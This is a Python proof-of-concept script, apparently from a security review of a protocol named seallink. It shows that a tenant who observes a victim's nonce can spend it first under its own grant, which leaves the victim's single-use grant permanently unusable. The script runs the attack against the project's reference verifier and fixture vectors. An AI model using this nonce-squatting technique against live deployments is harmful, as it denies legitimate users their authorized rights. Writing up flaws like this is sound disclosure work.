#!/usr/bin/env python3
"""PoC (authz/DoS): the nonce table is global per executor journal; squatting a nonce bricks a single_use grant.

`nonce` uniqueness is enforced across ALL grants and signers of an executor ("a reused nonce with a
different payload MUST refuse INVOKE_REPLAY"). Any tenant holding ANY valid grant at that executor
who learns a victim's nonce before the victim's invocation is admitted can spend it first. For an
ordinary grant the victim re-signs with a fresh nonce. For a single_use grant the seal has already
been spent with OP_RETURN 0x11 = content_addr(invocation) -- the nonce is frozen inside that
commitment -- so the right is permanently unusable: the committed invocation gets INVOKE_REPLAY and
every other invocation gets SEAL_SPENT (mismatched 0x11).

Precondition (honest): the attacker must OBSERVE the victim's nonce (transport observer / relay /
bridge) before first admission, e.g. while the victim waits for T_use to reach min_depth.

Fixture: published trace-03 (victim = single-use child #1 and its confirmed 0x11 spend). The second
tenant id/mallory with its own root grant on another slot of the same station is simulated.
"""
from __future__ import annotations

import copy
import json
import sys
from pathlib import Path

sys.dont_write_bytecode = True
root = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(root / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SLOT = "station:id/station-a:scratch"
PROSE = [
    "spec/SPEC-06-grants-and-delegation.md:80    'A reused nonce with a different payload MUST refuse INVOKE_REPLAY' (no per-grant / per-signer scope)",
    "spec/SPEC-06-grants-and-delegation.md:132   Step 3c: 'If nonce was already used for a different invocation_id, refuse INVOKE_REPLAY'",
    "spec/SPEC-06-grants-and-delegation.md:61-64 T_use commits invocation_content_addr BEFORE delivery (acyclic single-use)",
    "spec/SPEC-02-ledger-and-names.md:273        mismatched 0x11 presentation -> SEAL_SPENT (non-closing)",
    "tools/seallink_verifier.py:1013-1017, 8969  journal.nonces keyed by nonce only",
]


def h32(label: str) -> str:
    return sl.sha256(f"poc-authz-nonce:{label}".encode()).hex()


def kp(label: str) -> dict:
    sk = sl.deterministic_privkey(label)
    return {"sk": sk, "x": sl.xonly_pubkey(sk), "c": sl.compressed_pubkey(sk)}


def spk(policy: dict) -> str:
    return sl.compile_script_policy(policy)[0].hex()


def main() -> int:
    vec = json.loads((root / "vectors" / "trace-03-delegation-pool-single-use.json").read_text())
    parent = vec["parent_grant"]["object"]
    c1 = vec["child_1_single_use"]["object"]
    tr = vec["child_1_trace"]
    victim_inv = tr["invocation"]["object"]
    use_txid = tr["use_txid_wrapper"]
    st_a, w1 = kp("t3-station-a-rcpt"), kp("t3-worker1-req")
    assert victim_inv["signatures"]["policy"]["pks"] == [w1["x"]], "fixture key labels changed"

    chain = copy.deepcopy(vec["initial_chain_state"])
    for txid, patch in vec["confirm_use_tx_patch"]["txs"].items():  # victim's 0x11 spend is confirmed
        chain["txs"][txid].update(patch)

    # Second tenant: id/mallory with an ordinary root grant on another slot of the same station.
    m_owner, m_grant, m_req, m_seal = kp("poc-mallory-owner"), kp("poc-mallory-grant"), kp("poc-mallory-req"), kp("poc-mallory-seal")
    m_owner_pol = {"kind": "key", "pk": m_owner["c"]}
    m_reg = {"txid": h32("mallory-reg"), "vout": 0}
    chain["names"]["id/mallory"] = sv.make_name_history("id/mallory", m_reg, m_owner_pol, {"link": {"grant": m_grant["x"]}}, first_height=748000, update_height=749000)
    mg = {
        "capabilities": [{"action": "agent/tool", "quotas": [{"kind": "seallink/count", "max": "5", "resource": SLOT, "unit": "calls", "window": "term"}], "target": SLOT}],
        "executor": {"key": st_a["x"], "name": "id/station-a"},
        "genesis": GENESIS,
        "issuer": {"name": "id/mallory", "owner_policy": m_owner_pol, "registration": m_reg, "role_policy": {"m": 1, "pks": [m_grant["x"]]}},
        "network": "main", "not_after_height": 760000, "not_before_height": 750000,
        "recent_block": parent["payload"]["recent_block"],
        "recipient": {"key": m_req["x"], "mode": "key"},
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": {"script_policy": {"kind": "key", "pk": m_seal["c"]}, "txid": h32("mallory-seal"), "vout": 0}},
        "type": "seallink-grant/1",
    }
    mg_env = sl.sign_envelope(mg, [m_grant["sk"]])
    mgid, m_itx = sl.object_id(mg), h32("mallory-itx")
    prep = {"genesis": GENESIS, "grant_content_addr": sl.content_addr(mg_env), "grant_id": mgid, "type": "seallink-issuance/1"}
    chain["txs"][mg["revocation"]["seal"]["txid"]] = {
        "confirmed_height": 750002, "inputs": [sv.make_segwit_input(h32("mallory-fund"), 0)],
        "outputs": {"0": {"script_pubkey_hex": spk({"kind": "key", "pk": m_seal["c"]})}, "1": {"script_pubkey_hex": spk(m_owner_pol)}},
    }
    chain["txs"][m_itx] = {
        "confirmed_height": 750005, "inputs": [sv.make_segwit_input(mg["revocation"]["seal"]["txid"], 1)],
        "opreturn_hex": sl.encode_opreturn(0x01, sl.signing_digest(prep).hex(), 0x00).hex(), "outputs": {},
    }
    exec_a = copy.deepcopy(vec["station_a_config"])
    exec_a["station_slot_bindings"][SLOT] = [{"name": "id/mallory", "owner_policy": m_owner_pol, "registration": m_reg}]

    v = sv.Tier1Verifier()
    ch = sv.ChainView(chain)
    victim_bundle = {"grants": [parent, c1]}
    victim_nonce = victim_inv["payload"]["nonce"]

    # Control: untouched journal -> the victim's single-use invocation is admitted.
    r_ctl = v.admit_and_reserve(victim_inv, victim_bundle, ch, sv.FencedJournal.from_dict({"journal_id": h32("j-control")}), exec_a, use_txid=use_txid)

    # Attack: mallory spends the victim's nonce first under her OWN grant.
    jr = sv.FencedJournal.from_dict({"journal_id": h32("j-attack")})
    m_inv = sl.sign_envelope({
        "action": "agent/tool", "arguments": {"input_sha256": h32("m-in"), "max_output_bytes": "1", "tool_name": "noop"},
        "executor": {"key": st_a["x"], "name": "id/station-a"}, "exp": 1795221000, "genesis": GENESIS, "iat": 1795220000, "network": "main",
        "nonce": victim_nonce, "proof_path": [{"grant_id": mgid, "issuance_txid": m_itx}], "target": SLOT, "type": "seallink-invocation/1",
    }, [m_req["sk"]])
    r_m = v.admit_and_reserve(m_inv, {"grants": [mg_env]}, ch, jr, exec_a)
    r_v = v.admit_and_reserve(victim_inv, victim_bundle, ch, jr, exec_a, use_txid=use_txid)
    # The victim cannot switch to a fresh nonce: the seal is already spent for the committed invocation.
    resigned = sl.sign_envelope({**victim_inv["payload"], "nonce": h32("victim-fresh-nonce")}, [w1["sk"]])
    r_v2 = v.admit_and_reserve(resigned, victim_bundle, ch, jr, exec_a, use_txid=use_txid)
    c1_id = sl.object_id(c1["payload"])
    closed = jr.lookup_closure({"subject_id": c1_id, "subject_kind": "grant"}) is not None

    def fmt(r: sv.VerifierResult) -> str:
        return f"{r.verdict} {r.refusal_code} outcome={r.outcome}"

    print("Relevant rules:")
    for p in PROSE:
        print("  -", p)
    print()
    print(f"control (no interference) victim single-use invocation      : {fmt(r_ctl)}")
    print(f"attacker (other tenant, own grant, victim's nonce)           : {fmt(r_m)}")
    print("victim's committed invocation afterwards")
    print("  expected for an isolated tenant : ADMIT (nonce collision with a different grant/signer is irrelevant)")
    print(f"  actual                          : {fmt(r_v)}")
    print(f"victim re-signs with a fresh nonce (same seal spend)         : {fmt(r_v2)}")
    print(f"grant journal-closed? {closed}  -> the single-use right is unusable although never executed")
    ok = (
        r_ctl.verdict == "ADMIT" and r_m.verdict == "ADMIT"
        and r_v.refusal_code == "INVOKE_REPLAY" and r_v2.refusal_code == "SEAL_SPENT"
    )
    print()
    print("RESULT: CONFIRMED" if ok else "RESULT: NOT REPRODUCED")
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
